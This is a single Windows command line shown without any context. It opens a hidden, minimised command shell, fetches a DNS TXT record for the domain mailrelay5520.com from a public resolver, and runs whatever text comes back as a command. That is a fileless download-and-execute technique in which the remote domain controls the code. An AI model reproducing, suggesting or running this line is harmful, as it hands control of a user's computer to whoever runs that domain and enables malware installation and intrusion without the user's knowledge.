cmd /c start /min cmd /v /c "for /f "tokens=2 delims== " %a in ('nslookup -q^=txt mailrelay5520.com 8.8.8.8 ^| find "="') do %~a"
